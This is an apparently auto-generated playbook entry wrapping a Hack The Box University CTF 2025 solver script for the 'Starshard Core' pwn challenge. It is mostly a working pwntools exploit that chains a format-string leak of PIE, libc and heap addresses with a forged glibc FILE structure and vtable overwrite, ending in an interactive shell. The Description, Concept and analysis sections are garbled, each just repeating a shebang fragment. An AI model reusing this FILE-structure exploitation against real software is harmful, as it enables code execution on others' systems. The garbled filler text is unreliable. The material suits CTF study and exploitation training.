# solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7F6E983BD153A2F8`
> Repository: hackthebox/university-ctf-2025
> Original path: pwn/Starshard Core/htb/solver.py
> Source: https://github.com/hackthebox/university-ctf-2025/blob/9b92e41b064dcb366cb530282f6cd6bcb5e95522/pwn/Starshard%20Core/htb/solver.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** University CTF 2025
**Difficulty:** 

## Description

!/usr/bin/env python3 #r = process(fname)

## Concept

!/usr/bin/env python3 #r = process(fname)

## Objective

Use the documented solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solver
- binary_exploitation
- Python

## Tools

python, pwntools, gdb, file

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 #r = process(fname)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
#!/usr/bin/env python3
from pwn import *
import time
context.arch = "amd64"
context.terminal = ["tmux", "splitw", "-h"]

def expl():
  fname = "../challenge/starshard_core"
  elf = ELF(fname)
  libc = ELF("../challenge/glibc/libc.so.6")

  r = remote("localhost", 1337)
  #r = process(fname)
  '''
  gdb.attach(r, gdbscript="""
  b *__GI__IO_fwrite+48
  b *__GI__IO_fwrite+170
  c""")
  '''

  def arm(name=b"0xdeadbeef"):
    r.sendline(b"1")
    r.sendlineafter(b"Name: ", name)
    return r.recv(1024)
  
  def attach(size, fragment):
    r.sendline(b"2")
    r.sendlineafter(b"Size: ", str(size).encode())
    r.sendlineafter(b"Fragment:\n", fragment)

  def cancel():
    r.sendline(b"3")
  
  def commit():
    r.sendline(b"4")

  # fmt string leak PIE, heap, libc later
  r.sendlineafter(b"Name: ", b"%10$p.%29$p")
  r.recvuntil(b"Welcome ")
  leaks = [int(s, 0x10) for s in  r.recvuntil(b" ").decode().split(".")]
  print([hex(x) for x in leaks])
  elf.address = leaks[0] - 0x40
  libc.address = leaks[1] - 0x2e07d
  print(f"libc @ {hex(libc.address)}")
  print(f"elf  @ {hex(elf.address)}")
  assert libc.address & 0xfff == 0, "libc leak failed"
  assert elf.address & 0xfff == 0, "PIE leak failed"

  heap_base = u64(arm(name=b"A" * 24).split(b"A"*24)[1][:6].ljust(8, b"\x00")) - 0x2a0
  print(f"heap @ {hex(heap_base)}")
  assert heap_base & 0xfff == 0, "heap leak failed"

  fp_addr = heap_base + 0x2a0

  # Inspect initial FILE structure
  # Use address of original vtable to look for addresses
  #r.interactive()

  # padding to not consolidate freed FILE struct with top chunk
  attach(0x10, b"AAAA")

  wide_data_struct = b"\x00" * 0x68
  wide_data_struct += p64(elf.sym.ginger_gate)
  wide_data_struct += b"\x00" * (0xe0 - len(wide_data_struct))
  wide_data_struct += p64(fp_addr + 0x200) # overlapping

  attach(0x100, wide_data_struct)

  # free FILE struct
  cancel()

  # overwrite free FILE structure
  fp = FileStructure()
  fp._lock = fp_addr + 0xe0
  fp._wide_data = fp_addr + 0x200
  fp.vtable = libc.address + 0x21a000 #0x216fe0 
  fp = bytes(fp) + p64(0)
  attach(472, fp)

  print("Triggering fwrite...")
  commit()
  
  r.interactive()

if __name__ == "__main__":
  expl()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `hackthebox/university-ctf-2025`
- Path: `pwn/Starshard Core/htb/solver.py`
- Commit: `9b92e41b064dcb366cb530282f6cd6bcb5e95522`
- URL: https://github.com/hackthebox/university-ctf-2025/blob/9b92e41b064dcb366cb530282f6cd6bcb5e95522/pwn/Starshard%20Core/htb/solver.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
